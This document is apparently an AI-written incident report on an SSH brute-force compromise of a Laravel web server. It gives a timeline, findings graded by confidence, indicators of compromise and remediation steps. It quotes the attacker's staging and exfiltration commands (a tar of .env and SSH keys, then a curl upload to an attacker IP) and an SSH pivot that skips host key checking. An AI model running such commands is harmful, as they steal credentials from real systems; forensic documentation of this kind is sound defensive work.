All 11 claims accepted. Here is the final incident report.

---

# Incident Report — web01 Compromise

## Executive Summary

On **April 13**, the Ubuntu web server `web01` was compromised via an SSH password brute-force attack. The attacker exfiltrated application secrets, configuration files, and SSH private keys, then attempted to pivot to an internal host. No persistence was installed — this was a smash-and-grab operation.

## Attack Timeline

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 – 02:13:15 | **Brute force**: 46 automated password attempts against `deploy` from `198.51.100.147` (3-second cadence) |
| 02:13:22 | **Initial access**: Successful SSH password login as `deploy` (auth.log line 271) |
| ~02:13 – 02:15 | **Recon**: `id`, `uname -a`, `cat /etc/passwd` |
| ~02:15 – 02:25 | **Credential access**: Read `/var/www/shop/.env` (Laravel secrets file) |
| ~02:25 – 02:30 | **Data staging**: `tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh` |
| ~02:30 – 02:32 | **Exfiltration**: `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` |
| ~02:32 – 02:33 | **Cleanup**: `rm -f /tmp/.c.tgz` |
| ~02:33 – 02:37 | **Lateral movement**: SSH from web01 to `10.20.0.31` as `deploy` using stolen ed25519 key |
| 02:37:42 | **Session closed** |

## Findings by Confidence

### CONFIRMED (independently verified)

1. **Brute force from 198.51.100.147** — 46 failed SSH password attempts targeting the `deploy` account over ~2 minutes. The 3-second interval and single-target focus indicate an automated tool (e.g., Hydra).
2. **Successful login after brute force** — Password authentication succeeded on attempt 47 at 02:13:22, 7 seconds after the last failure.
3. **Host reconnaissance** — `id`, `uname -a`, `cat /etc/passwd` (bash_history lines 14–16).
4. **Secrets file read** — `cat /var/www/shop/.env` (bash_history line 18).
5. **Data exfiltration** — Sensitive files archived and uploaded to the attacker's server at `198.51.100.147:8000` (bash_history lines 19–20).
6. **Anti-forensics** — Staging file deleted (bash_history line 21).
7. **Lateral movement attempt** — SSH to internal host `10.20.0.31` as `deploy` with `-o StrictHostKeyChecking=no` (bash_history line 23). Whether this succeeded cannot be determined from web01's evidence alone.
8. **No persistence installed** — All persistence surfaces (cron, systemd, SSH keys, user accounts, shell init, ld.so.preload) are clean.
9. **Initial access vector was SSH brute force only** — No web exploitation or other vectors observed.

### INFERENCE (high confidence, not independently verifiable)

10. **Weak password on deploy account** — Success after only 46 attempts implies a dictionary-common password.
11. **Exfiltrated data scope** — The `.env` file likely contains database credentials, API keys, and Laravel's `APP_KEY`. The `config/` directory contains application routing and service configs. The `.ssh/` directory contains the ed25519 private key used for lateral movement. All these credentials should be treated as compromised.

## What Was Taken

| Data | Impact |
|---|---|
| `/var/www/shop/.env` | Database passwords, API keys, APP_KEY (encryption secret) |
| `/var/www/shop/config/` | Application configuration (DB hosts, service endpoints) |
| `/home/deploy/.ssh/` | SSH private keys — enables access to any host trusting these keys |

## Indicators of Compromise

| IOC | Type | Context |
|---|---|---|
| `198.51.100.147` | IPv4 | Attacker source IP — brute force, login, and exfil destination |
| `198.51.100.147:8000` | Service | HTTP exfiltration endpoint |
| `10.20.0.31` | IPv4 (internal) | Lateral movement target |
| `/tmp/.c.tgz` | Filename | Staging archive (deleted by attacker) |

## What Was NOT Observed

- No backdoor accounts created
- No persistence mechanisms (cron jobs, systemd services, authorized_keys modifications)
- No privilege escalation (attacker never ran sudo)
- No web application exploitation
- No webshells deployed
- Background scanner noise (15 single-attempt probes from various IPs targeting generic usernames like `admin`, `oracle`, `ubuntu`) is unrelated to this intrusion

## Recommendations

1. **Rotate immediately**: All credentials in `.env`, the deploy SSH keypair, and any API keys in the config directory
2. **Investigate 10.20.0.31**: Check whether the lateral movement SSH succeeded
3. **Disable password auth**: Enforce pubkey-only SSH (`PasswordAuthentication no` in sshd_config) — the deploy account was the only one using password auth; all legitimate logins used publickey
4. **Deploy fail2ban** or equivalent rate-limiting — 46 attempts in 2 minutes should have been blocked
5. **Assess database exposure**: If the `.env` DB credentials are still valid, assume database contents are at risk